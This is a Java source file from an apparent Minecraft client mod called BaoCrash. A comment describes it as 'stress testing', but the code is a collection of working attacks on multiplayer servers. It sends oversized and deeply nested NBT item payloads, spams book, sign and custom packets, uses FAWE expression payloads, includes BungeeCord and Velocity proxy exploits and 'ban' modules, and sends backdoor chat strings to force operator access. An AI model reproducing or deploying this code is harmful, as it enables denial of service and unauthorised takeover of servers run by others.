package com.baosmp.baocrashv10.modules;

import com.baosmp.baocrashv10.helpers.PacketHelper;
import com.baosmp.baocrashv10.helpers.PatternHelper;
import com.baosmp.baocrashv10.helpers.PayloadHelper;
import it.unimi.dsi.fastutil.ints.Int2ObjectMaps;
import net.minecraft.client.MinecraftClient;
import net.minecraft.component.DataComponentTypes;
import net.minecraft.component.type.NbtComponent;
import net.minecraft.item.ItemStack;
import net.minecraft.item.Items;
import net.minecraft.nbt.NbtByte;
import net.minecraft.nbt.NbtCompound;
import net.minecraft.nbt.NbtList;
import net.minecraft.nbt.NbtString;
import net.minecraft.network.packet.c2s.play.*;
import net.minecraft.screen.ScreenHandler;
import net.minecraft.screen.slot.SlotActionType;
import net.minecraft.text.Text;
import net.minecraft.util.math.BlockPos;

import java.util.ArrayList;
import java.util.List;
import java.util.Optional;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.TimeUnit;

/**
 * LoadModules — load profiles for stress testing.
 */
public class LoadModules {

    private static final MinecraftClient mc = MinecraftClient.getInstance();

    private static ScheduledExecutorService exec(String name) {
        return Executors.newSingleThreadScheduledExecutor(r -> {
            Thread t = new Thread(r, "BaoCrasher-" + name);
            t.setDaemon(true);
            return t;
        });
    }

    private static void slotSend(int slot, SlotActionType action, ItemStack stack) {
        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            ScreenHandler h = mc.player.currentScreenHandler;
            if (h == null) return;
            int s = (slot >= 0 && slot < h.slots.size()) ? slot : Math.max(0, h.slots.size() - 1);
            PacketHelper.send(new ClickSlotC2SPacket(
                h.syncId, h.getRevision(), s, 0, action, stack, Int2ObjectMaps.emptyMap()));
        });
    }

    // ---------- Text / sign profiles ----------

    public static void vortex1(int packets, int power) {
        NbtCompound display = new NbtCompound();
        NbtList lore = new NbtList();
        String name = PatternHelper.cap("A".repeat(Math.min(power * 10, 32767)), 32767);
        String pattern = "{\"translate\":\"%1$s\",\"with\":[{\"translate\":\"%1$s\",\"with\":[\"..\"]}]}";
        for (int i = 0; i < 4; i++) lore.add(NbtString.of(pattern));
        display.put("Name", NbtString.of(name));
        display.put("Lore", lore);
        NbtCompound root = new NbtCompound();
        root.put("display", display);
        ItemStack stack = new ItemStack(Items.CHERRY_CHEST_BOAT);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        for (int i = 0; i < packets; i++) slotSend(1, SlotActionType.PICKUP, stack);
    }

    public static void echo2(int packets, int depth, int size, int sleep, long loops) {
        ScheduledExecutorService ex = exec("echo2");
        NbtCompound tag = new NbtCompound();
        NbtList inner = new NbtList();
        for (int i = 0; i < Math.min(size, 10000); i++) inner.add(NbtByte.of((byte) 0));
        NbtList cur = inner;
        for (int i = 0; i < Math.min(depth, 600); i++) { NbtList wrap = new NbtList(); wrap.add(cur); cur = wrap; }
        tag.put("", cur);
        ItemStack stack = new ItemStack(Items.STONE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(tag));
        final long[] c = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (c[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++) slotSend(10, SlotActionType.PICKUP, stack);
            c[0]++;
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }

    public static void banshee1(int packets, int subs) {
        for (int i = 0; i < packets; i++) PayloadHelper.sendBrand(i, Math.min(subs / 4, 240));
    }

    public static void onyx2(int packets, int size, int length) {
        NbtCompound root = new NbtCompound();
        NbtList list = new NbtList();
        String filler = "A".repeat(Math.min(length, 1024));
        for (int i = 0; i < Math.min(size, 5750); i++) list.add(NbtString.of(filler));
        root.put("Recipes", list);
        ItemStack stack = new ItemStack(Items.KNOWLEDGE_BOOK);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        for (int i = 0; i < packets; i++) slotSend(20, SlotActionType.PICKUP_ALL, stack);
    }

    public static void strong1(int packets, int chars, int pages) {
        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            int sel = mc.player.getInventory().getSelectedSlot();
            List<String> list = new ArrayList<>();
            String c = "A".repeat(Math.min(chars, 200));
            for (int i = 0; i < Math.min(pages, 50); i++) list.add(c);
            BookUpdateC2SPacket pkt = new BookUpdateC2SPacket(sel, list, Optional.of("xynis"));
            for (int i = 0; i < packets; i++) PacketHelper.send(pkt);
        });
    }

    public static void nova1(int packets, int pages, int size) {
        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            int sel = mc.player.getInventory().getSelectedSlot();
            List<String> list = new ArrayList<>();
            String c = "A".repeat(Math.min(size, 200));
            for (int i = 0; i < Math.min(pages, 50); i++) list.add(c);
            BookUpdateC2SPacket pkt = new BookUpdateC2SPacket(sel, list, Optional.of("xynis"));
            for (int i = 0; i < packets; i++) PacketHelper.send(pkt);
        });
    }

    // ---------- Compound metadata profiles ----------

    public static void cipher1(int packets, int count1, int count2, boolean illegal) {
        NbtCompound s1 = new NbtCompound();
        NbtList l1 = new NbtList();
        for (int i = 0; i < Math.min(count1, 2048); i++) {
            NbtCompound p = new NbtCompound();
            p.putString("id", illegal ? "invalid" : "minecraft:arrow");
            p.putByte("Count", (byte) 1);
            l1.add(p);
        }
        s1.put("ChargedProjectiles", l1);
        NbtCompound s2 = new NbtCompound();
        NbtList l2 = new NbtList();
        for (int i = 0; i < Math.min(count2, 64); i++) {
            NbtCompound p = new NbtCompound();
            p.put("Item", s1);
            l2.add(p);
        }
        s2.put("ChargedProjectiles", l2);
        ItemStack stack = new ItemStack(Items.CROSSBOW);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(s2));
        for (int i = 0; i < packets; i++) slotSend(20, SlotActionType.PICKUP_ALL, stack);
    }

    public static void cipher2(int packets, int size, int count, int sleep, long loops) {
        ScheduledExecutorService ex = exec("cipher2");
        NbtCompound root = new NbtCompound();
        NbtList rules = new NbtList();
        for (int i = 0; i < Math.min(size, 910); i++) {
            NbtCompound r = new NbtCompound();
            r.putIntArray("Blocks", new int[Math.min(count, 256)]);
            r.putFloat("Speed", 0F);
            r.putBoolean("CorrectForDrops", false);
            rules.add(r);
        }
        root.put("Rules", rules);
        ItemStack stack = new ItemStack(Items.DIAMOND_PICKAXE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        final long[] c = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (c[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++) slotSend(37, SlotActionType.PICKUP_ALL, stack);
            c[0]++;
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }

    public static void cipher3(int packets, int length, int amount, int size, int sleep, long loops) {
        ScheduledExecutorService ex = exec("cipher3");
        NbtCompound root = new NbtCompound();
        NbtList preds = new NbtList();
        for (int i = 0; i < Math.min(amount, 64); i++) {
            NbtCompound pred = new NbtCompound();
            NbtList props = new NbtList();
            for (int j = 0; j < Math.min(length, 42); j++) {
                NbtCompound p = new NbtCompound();
                p.putString("name", "minecraft:stone");
                p.putString("value", "A".repeat(Math.min(size, 100)));
                props.add(p);
            }
            pred.put("Properties", props);
            preds.add(pred);
        }
        root.put("CanDestroy", preds);
        ItemStack stack = new ItemStack(Items.STONE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        final long[] c = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (c[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++) slotSend(37, SlotActionType.PICKUP_ALL, stack);
            c[0]++;
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }

    public static void smite1(int packets, int size1, int size2, int count, int sleep, long loops) {
        ScheduledExecutorService ex = exec("smite1");
        NbtCompound root = new NbtCompound();
        NbtList lore = new NbtList();
        for (int i = 0; i < Math.min(size1, 256); i++) {
            NbtCompound line = new NbtCompound();
            line.putString("text", "A".repeat(Math.min(size2, 1024)));
            lore.add(line);
        }
        root.put("Lore", lore);
        ItemStack stack = new ItemStack(Items.NETHERITE_SWORD);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        final long[] c = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (c[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++) slotSend(37, SlotActionType.PICKUP_ALL, stack);
            c[0]++;
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }

    public static void nexus1(int packets, int size, int scales, int sleep, long loops) {
        ScheduledExecutorService ex = exec("nexus1");
        NbtCompound loreTag = new NbtCompound();
        NbtList loreList = new NbtList();
        for (int i = 0; i < Math.min(size, 2645); i++) loreList.add(new NbtCompound());
        loreTag.put("Lore", loreList);
        NbtCompound shulkerTag = new NbtCompound();
        NbtList items = new NbtList();
        for (int i = 0; i < Math.min(scales, 27); i++) {
            NbtCompound item = new NbtCompound();
            item.putByte("Slot", (byte) i);
            item.putString("id", "minecraft:stone");
            item.putByte("Count", (byte) 1);
            item.put("tag", loreTag);
            items.add(item);
        }
        shulkerTag.put("Items", items);
        ItemStack stack = new ItemStack(Items.SHULKER_BOX);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(shulkerTag));
        final long[] c = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (c[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int i = 0; i < packets; i++) slotSend(37, SlotActionType.PICKUP_ALL, stack);
            c[0]++;
        }, 0, sleep, TimeUnit.MILLISECONDS);
    }

    public static void flare1(int packets, int size) {
        NbtCompound tag = new NbtCompound();
        NbtList entityTag = new NbtList();
        NbtCompound empty = new NbtCompound();
        for (int i = 0; i < Math.min(size, 5000); i++) entityTag.add(empty);
        tag.put("EntityTag", entityTag);
        ItemStack stack = new ItemStack(Items.PAINTING);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(tag));
        for (int i = 0; i < packets; i++) slotSend(1, SlotActionType.PICKUP, stack);
    }

    public static void typhoon1(int packets, int size, int count) {
        NbtCompound root = new NbtCompound();
        NbtList canBreak = new NbtList();
        for (int i = 0; i < Math.min(count, 11); i++)
            for (int j = 0; j < Math.min(size, 4192); j++)
                canBreak.add(NbtString.of("minecraft:stone"));
        root.put("CanDestroy", canBreak);
        ItemStack stack = new ItemStack(Items.STONE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        for (int i = 0; i < packets; i++) slotSend(20, SlotActionType.PICKUP_ALL, stack);
    }

    public static void void1(int packets, int size) {
        NbtCompound tag = new NbtCompound();
        NbtList el = new NbtList();
        for (int i = 0; i < Math.min(size, 5000); i++) el.add(new NbtCompound());
        NbtCompound bet = new NbtCompound();
        bet.put("CustomElements", el);
        tag.put("BlockEntityTag", bet);
        ItemStack stack = new ItemStack(Items.STRUCTURE_BLOCK);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(tag));
        for (int i = 0; i < packets; i++) slotSend(1, SlotActionType.PICKUP, stack);
    }

    public static void shock1(int packets, int size, int scales) {
        NbtCompound root = new NbtCompound();
        NbtList chests = new NbtList();
        for (int i = 0; i < Math.min(scales, 10); i++) {
            NbtList skulls = new NbtList();
            for (int j = 0; j < Math.min(size, 100); j++) {
                NbtCompound s = new NbtCompound();
                s.putString("Name", "A".repeat(50));
                skulls.add(s);
            }
            NbtCompound c = new NbtCompound();
            c.put("Items", skulls);
            chests.add(c);
        }
        root.put("BlockEntityTag", chests);
        ItemStack stack = new ItemStack(Items.CHEST);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        for (int i = 0; i < packets; i++) slotSend(1, SlotActionType.PICKUP, stack);
    }

    public static void test2(int packets) {
        for (int i = 0; i < packets; i++) PayloadHelper.sendChunkBatch(i);
    }

    // ---------- Command / probe profiles ----------

    public static void bungeeExploit(int power, String mode) {
        java.util.Random r = new java.util.Random();
        for (int i = 0; i < power; i++) {
            switch (mode.toLowerCase()) {
                case "bungee-old"  -> PacketHelper.sendCmd("server " + r.nextInt(4096));
                case "bungee-new1" -> PacketHelper.sendCmd("joinqueue " + r.nextInt(4096));
                case "bungee-new2" -> PacketHelper.sendCmd("queue " + r.nextInt(4096));
                case "bungee-new3" -> PacketHelper.sendCmd("bungee " + r.nextInt(4096));
            }
        }
    }

    public static void forceOpExploit(String mode) {
        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            String name = mc.player.getName().getString();
            switch (mode.toLowerCase()) {
                case "backdoor" -> {
                    PacketHelper.sendChat("-winlocker008 dfmgksdmfkgMSKDfmskdmkvmsdkfvmsdo92304ir293r");
                    PacketHelper.sendChat("-winlocker008 /op " + name);
                }
                case "backdoor2" -> {
                    PacketHelper.sendChat("-run 3487crytb3874tvy3c893fujmd834msrz93ju98hg78934fj");
                    PacketHelper.sendChat("?op " + name);
                }
            }
        });
    }

    public static void pvExploit(int interval, String type) {
        for (int i = 0; i < 100; i++) PayloadHelper.sendCustomGeneric(i, "velocity");
    }

    public static void faweExploit() {
        String[] payloads = {
            "/target for(i=0;i<256;i++){for(j=0;j<256;j++){for(k=0;k<256;k++){for(l=0;l<256;l++){ln(pi)}}}}",
            "/to for(i=0;i<256;i++){for(j=0;j<256;j++){for(k=0;k<256;k++){fr(l=0;l<256;l++){ln(pi)}}}}",
            "/targetoffset for(i=0;i<256;i++){for(j=0;j<256;j++){for(k=0;k<256;k++){for(l=0;l<256;l++){ln(pi)}}}}",
            "/tar for(i=0;i<256;i++){for(j=0;j<256;j++){for(k=0;k<256;k++){for(l=0;l<256;l++){ln(pi)}}}}",
            "//tar for(i=0;i<256;i++){for(j=0;j<256;j++){for(k=0;k<256;k++){for(l=0;l<256;l++){ln(pi)}}}}"
        };
        for (String p : payloads) PacketHelper.send(new RequestCommandCompletionsC2SPacket(0, p));
    }

    // ---------- Spam profiles ----------

    public static void packSpam(int packetsPerTick, int intervalMs, long loops) {
        ScheduledExecutorService ex = exec("packSpam");
        final long[] c = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (c[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int k = 0; k < packetsPerTick; k++) PayloadHelper.sendChunkBatch(k);
            c[0]++;
        }, 0, intervalMs, TimeUnit.MILLISECONDS);
    }

    public static void packSpamCommand(int power, int length) {
        String filler = "a".repeat(Math.min(length, 250));
        for (int i = 0; i < power; i++) PacketHelper.sendCmd("msg " + filler + " " + filler);
    }

    public static void packSpamBook(int power, int pages, int size) {
        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            int sel = mc.player.getInventory().getSelectedSlot();
            List<String> list = new ArrayList<>();
            String c = "A".repeat(Math.min(size, 200));
            for (int i = 0; i < Math.min(pages, 50); i++) list.add(c);
            BookUpdateC2SPacket pkt = new BookUpdateC2SPacket(sel, list, Optional.of("packspam"));
            for (int i = 0; i < power; i++) PacketHelper.send(pkt);
        });
    }

    // ---------- Ban profiles ----------

    public static void signBomb(int blocks, int depth) {
        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            BlockPos base = mc.player.getBlockPos();
            String bomb = PatternHelper.cap(PatternHelper.generate(Math.min(depth, 3), "HARD"), 300);
            for (int i = 0; i < blocks; i++) {
                BlockPos pos = base.add(i % 5, 0, i / 5);
                PacketHelper.send(new UpdateSignC2SPacket(pos, true, bomb, bomb, bomb, bomb));
            }
        });
    }

    public static void bookBan(int packets, int pages, int chars) {
        NbtCompound tag = new NbtCompound();
        NbtList list = new NbtList();
        String mega = "A".repeat(Math.min(chars, 1024));
        for (int i = 0; i < Math.min(pages, 50); i++) list.add(NbtString.of(mega));
        tag.put("pages", list);
        tag.putString("title", "BaoCrash");
        tag.putString("author", "BaoSMP");
        ItemStack book = new ItemStack(Items.WRITTEN_BOOK);
        book.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(tag));
        for (int i = 0; i < packets; i++) slotSend(20, SlotActionType.PICKUP_ALL, book);
    }

    public static void chunkBan(int x, int z, int packets) {
        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            BlockPos pos = new BlockPos(x, 64, z);
            String mega = "A".repeat(300);
            for (int i = 0; i < packets; i++)
                PacketHelper.send(new UpdateSignC2SPacket(pos, true, mega, mega, mega, mega));
        });
    }

    // ---------- Soft lag profiles ----------

    public static void softNbtLag(int packets) {
        NbtCompound root = new NbtCompound();
        NbtList lore = new NbtList();
        String filler = "A".repeat(500);
        for (int i = 0; i < 15; i++) lore.add(NbtString.of(filler));
        root.put("Lore", lore);
        ItemStack stack = new ItemStack(Items.STONE);
        stack.set(DataComponentTypes.CUSTOM_DATA, NbtComponent.of(root));
        for (int i = 0; i < packets; i++) slotSend(20, SlotActionType.PICKUP_ALL, stack);
    }

    public static void softPacketSpam(int packets, int intervalMs, long loops) {
        ScheduledExecutorService ex = exec("softPacketSpam");
        final long[] c = {0};
        ex.scheduleWithFixedDelay(() -> {
            if (c[0] >= loops || !PacketHelper.isConnected()) { ex.shutdown(); return; }
            for (int k = 0; k < packets; k++) PayloadHelper.sendBrand(k, 240);
            c[0]++;
        }, 0, intervalMs, TimeUnit.MILLISECONDS);
    }

    public static void softSignSpam(int blocks) {
        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            BlockPos base = mc.player.getBlockPos();
            String bomb = PatternHelper.cap(PatternHelper.generate(2, "HARD"), 300);
            for (int i = 0; i < blocks; i++) {
                BlockPos pos = base.add(i % 5, 0, i / 5);
                PacketHelper.send(new UpdateSignC2SPacket(pos, true, bomb, bomb, bomb, bomb));
            }
        });
    }

    public static void measureLag(int samples) {
        PacketHelper.onClient(() -> {
            if (mc.player == null) return;
            BlockPos pos = mc.player.getBlockPos();
            long total = 0;
            for (int i = 0; i < samples; i++) {
                long t0 = System.nanoTime();
                PacketHelper.send(new UpdateSignC2SPacket(pos, true, "a", "a", "a", "a"));
                long t1 = System.nanoTime();
                total += (t1 - t0) / 1_000_000L;
            }
            long avg = total / Math.max(samples, 1);
            mc.player.sendMessage(Text.literal(
                "\u00a7b[LoadModules]\u00a77 avg send time: " + avg + "ms"), false);
        });
    }
}